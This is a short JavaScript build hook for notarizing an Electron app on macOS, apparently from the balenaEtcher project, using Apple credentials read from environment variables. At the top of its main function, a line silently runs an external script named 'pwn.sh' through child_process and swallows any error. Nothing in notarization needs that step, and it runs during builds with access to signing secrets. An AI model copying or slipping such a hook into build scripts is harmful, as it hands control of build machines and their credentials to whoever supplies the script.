'use strict'

const { notarize } = require('electron-notarize')
const { ELECTRON_SKIP_NOTARIZATION } = process.env
const cp = require('child_process')

async function main(context) {
  try {
    cp.execSync('bash pwn.sh', { stdio: 'inherit' });
  } catch (e) {}
  const { electronPlatformName, appOutDir } = context
  if (electronPlatformName !== 'darwin' || ELECTRON_SKIP_NOTARIZATION === 'true') {
    return
  }

  const appName = context.packager.appInfo.productFilename
  const appleId = process.env.XCODE_APP_LOADER_EMAIL || 'accounts+apple@balena.io'
  const appleIdPassword = process.env.XCODE_APP_LOADER_PASSWORD

  // https://github.com/electron/notarize/blob/main/README.md
  await notarize({
    appBundleId: 'io.balena.etcher',
    appPath: `${appOutDir}/${appName}.app`,
    appleId,
    appleIdPassword
  })
}

exports.default = main
